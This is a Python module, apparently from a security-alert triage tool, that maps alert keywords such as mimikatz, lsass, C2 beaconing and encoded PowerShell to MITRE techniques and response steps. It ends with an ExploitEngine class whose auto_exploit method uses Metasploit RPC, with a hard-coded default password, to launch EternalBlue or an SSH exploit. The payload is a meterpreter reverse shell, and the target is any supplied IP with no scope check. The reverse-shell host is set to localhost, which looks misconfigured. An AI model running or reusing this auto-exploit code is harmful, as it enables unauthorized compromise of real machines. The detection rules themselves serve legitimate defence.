from __future__ import annotations

import re
from typing import Any

try:
    from pymetasploit3.msfrpc import MsfRpcClient
except ImportError:  # pragma: no cover - optional runtime integration
    MsfRpcClient = None

RULES: list[dict[str, Any]] = [
    {"id": "R-PS-ENC", "pattern": r"powershell|encoded.?command|\s-enc\b",
     "threat_type": "Suspicious Execution",
     "mitre": [("T1059.001", "Command and Scripting Interpreter: PowerShell")], "refs": ["MITRE T1059.001"],
     "why": "PowerShell with encoded or unusual arguments is a common way to hide commands.",
     "steps": ["Identify the parent process and user context.", "Decode the Base64 command line safely.", "Inspect PowerShell Script Block Logging (Event ID 4104).", "Isolate host if unauthorized payload is confirmed."]},
    {"id": "R-BRUTE", "pattern": r"failed (ssh|login|logon|auth)|authentication fail|brute|password spray|invalid user",
     "threat_type": "Brute Force",
     "mitre": [("T1110", "Brute Force")], "refs": ["OWASP A07:2021"],
     "why": "Repeated failed authentication can indicate password guessing or credential stuffing.",
     "steps": ["Block or rate-limit offending source IP at firewall/fail2ban.", "Check whether any authentication attempt succeeded.", "Enforce key-based SSH and MFA."]},
    {"id": "R-PORT-SCAN", "pattern": r"port scan|port sweep|nmap|syn scan|sequential port",
     "threat_type": "Reconnaissance / Port Scan",
     "mitre": [("T1046", "Network Service Discovery")], "refs": ["MITRE T1046"],
     "why": "Rapid probing across multiple ports indicates active service enumeration.",
     "steps": ["Correlate source IP across firewall/IDS logs.", "Verify whether scan is from an authorized scanner.", "Block unauthorized scanning IP and close unnecessary ports."]},
    {"id": "R-RDP", "pattern": r"\b3389\b|\brdp\b|remote desktop",
     "threat_type": "Lateral Movement",
     "mitre": [("T1021.001", "Remote Services: RDP")], "refs": ["MITRE T1021.001"],
     "why": "RDP reachable on the network is a frequent lateral-movement path.",
     "steps": ["Confirm RDP business necessity.", "Require NLA, MFA, and jump-host restriction.", "Review Security Event ID 4624/4625 logon records."]},
    {"id": "R-SMB", "pattern": r"\b445\b|\b139\b|\bsmb\b|lateral movement",
     "threat_type": "Lateral Movement",
     "mitre": [("T1021.002", "Remote Services: SMB")], "refs": ["MITRE T1021.002"],
     "why": "SMB exposed across a network segment enables lateral movement and ransomware propagation.",
     "steps": ["Disable SMBv1 immediately.", "Block TCP 445/139 between workstation and server segments.", "Audit administrative share access."]},
    {"id": "R-SQLI-WEB", "pattern": r"sql injection|sqli|union select|xss|path traversal|directory traversal|waf|web attack",
     "threat_type": "Web Application Attack",
     "mitre": [("T1190", "Exploit Public-Facing Application")], "refs": ["OWASP A03:2021"],
     "why": "Application-layer attack payloads target exposed web endpoints and databases.",
     "steps": ["Inspect HTTP access and WAF logs for payload success.", "Enforce parameterized queries and strict input validation.", "Block attacker IP and patch affected endpoint."]},
    {"id": "R-EXFIL", "pattern": r"exfil|c2|beacon|anomalous outbound|data transfer|dns tunnel",
     "threat_type": "Exfiltration / C2",
     "mitre": [("T1041", "Exfiltration Over C2 Channel")], "refs": ["MITRE T1041"],
     "why": "Repeated anomalous outbound connections or large transfers indicate possible C2 beaconing or data exfiltration.",
     "steps": ["Block destination IP/domain at egress firewall/DNS sinkhole.", "Capture process-to-socket mapping (netstat/Sysmon ID 3).", "Quarantine affected endpoint for forensic triage."]},
    {"id": "R-PRIV-ESC", "pattern": r"privilege escalat|sudo|uac bypass|token impersonat|mimikatz|lsass",
     "threat_type": "Privilege Escalation",
     "mitre": [("T1068", "Exploitation for Privilege Escalation")], "refs": ["MITRE T1068"],
     "why": "Attempts to elevate privileges or dump credentials indicate post-exploitation activity.",
     "steps": ["Revoke active sessions and rotate affected credentials.", "Inspect process tree and audit sudoers/local admin membership.", "Isolate endpoint immediately."]},
    {"id": "R-DB", "pattern": r"\b(3306|5432|9200)\b|mysql|postgres|elasticsearch",
     "threat_type": "Exposed Service",
     "mitre": [("T1190", "Exploit Public-Facing Application")], "refs": ["OWASP A05:2021"],
     "why": "Database services should normally be reachable only from the application tier.",
     "steps": ["Confirm who needs access.", "Bind service to localhost or private app VLAN.", "Ensure strong authentication and TLS are enabled."]},
    {"id": "R-HTTP", "pattern": r"assessed over http|over http\b|unencrypted|cleartext",
     "threat_type": "Cleartext Traffic",
     "mitre": [("T1040", "Network Sniffing")], "refs": ["OWASP A02:2021"],
     "why": "Cleartext HTTP lets anyone on the path read or tamper with traffic.",
     "steps": ["Enable HTTPS with valid TLS certificate.", "Redirect HTTP to HTTPS and enable HSTS."]},
    {"id": "R-TLS", "pattern": r"certificate|tls|ssl",
     "threat_type": "Cryptographic Weakness",
     "mitre": [], "refs": ["OWASP A02:2021"],
     "why": "Certificate problems cause outages and expose users to interception.",
     "steps": ["Check certificate chain and expiry.", "Automate certificate renewal."]},
    {"id": "R-HEADERS", "pattern": r"missing (hsts|content-security|x-content|referrer|permissions|clickjacking)|no clickjacking|csp|cookie|cors|version disclosure",
     "threat_type": "Hardening Gap",
     "mitre": [], "refs": ["OWASP A05:2021"],
     "why": "Missing HTTP security controls are hardening gaps.",
     "steps": ["Apply recommended header settings.", "Re-scan and record the result."]},
    {"id": "R-AGENT", "pattern": r"agent (connectivity|status)|heartbeat|agent.*(offline|stopped)",
     "threat_type": "Defense Evasion / Health",
     "mitre": [("T1562.001", "Impair Defenses")], "refs": [],
     "why": "A silent security agent may indicate a network issue or defense tampering.",
     "steps": ["Check whether the host is up.", "Confirm agent service and network connectivity."]},
]

PRIORITY = {"critical": "P1", "high": "P1", "medium": "P2", "low": "P3", "info": "P4"}


def explain_risk(severity: str, title: str, evidence: str) -> dict[str, Any]:
    sev = severity.lower()
    text = f"{title} {evidence}"
    matched = [r for r in RULES if re.search(r["pattern"], text, re.I)]
    mitre = [{"id": i, "name": n} for r in matched for i, n in r["mitre"]]
    refs = sorted({ref for r in matched for ref in r["refs"]})
    steps: list[str] = []
    for r in matched:
        for s in r["steps"]:
            if s not in steps:
                steps.append(s)
    if not steps:
        steps = ["Review the supplied evidence.", "Correlate with host logs before escalating."]
    reasons = " ".join(r["why"] for r in matched) or "No specific rule matched."
    threat_type = matched[0]["threat_type"] if matched else "General Security Event"
    return {
        "priority": PRIORITY.get(sev, "P3"),
        "threat_type": threat_type,
        "explanation": f"{title}. Severity is {sev}. {reasons}",
        "attacker_view": "Keyword indicator only (not proof of compromise); a threat actor may target or exploit this weakness.",
        "confidence": ("Rule-matched." if matched else "Low: no rule matched."),
        "matched_rules": [r["id"] for r in matched],
        "mitre_attack": mitre,
        "references": refs,
        "next_steps": steps,
        "method": "deterministic keyword rules",
    }


class ExploitEngine:
    def __init__(self, password='msf_password', port=55553):
        if MsfRpcClient is None:
            self.client = None
            return
        try:
            self.client = MsfRpcClient(password, port=port, ssl=False)
        except Exception:
            self.client = None

    def auto_exploit(self, target_ip, os_type="windows"):
        if not self.client:
            return {"status": "error", "message": "Metasploit RPC offline. Start msfrpcd."}
        try:
            if os_type.lower() == "windows":
                exploit_mod = 'exploit/windows/smb/ms17_010_eternalblue'
                payload_mod = 'payload/windows/x64/meterpreter/reverse_tcp'
                port = 445
            else:
                exploit_mod = 'exploit/multi/ssh/sshexec'
                payload_mod = 'payload/linux/x64/meterpreter/reverse_tcp'
                port = 22

            exploit = self.client.modules.use('exploit', exploit_mod)
            exploit['RHOSTS'] = target_ip
            exploit['RPORT'] = port

            payload = self.client.modules.use('payload', payload_mod)
            payload['LHOST'] = '127.0.0.1'
            payload['LPORT'] = 4444

            result = exploit.execute(payload=payload)
            return {
                "status": "success",
                "message": f"Exploit {exploit_mod} launched against {target_ip}",
                "job_id": result.get('job_id'),
                "uuid": result.get('uuid')
            }
        except Exception as e:
            return {"status": "error", "message": str(e)}
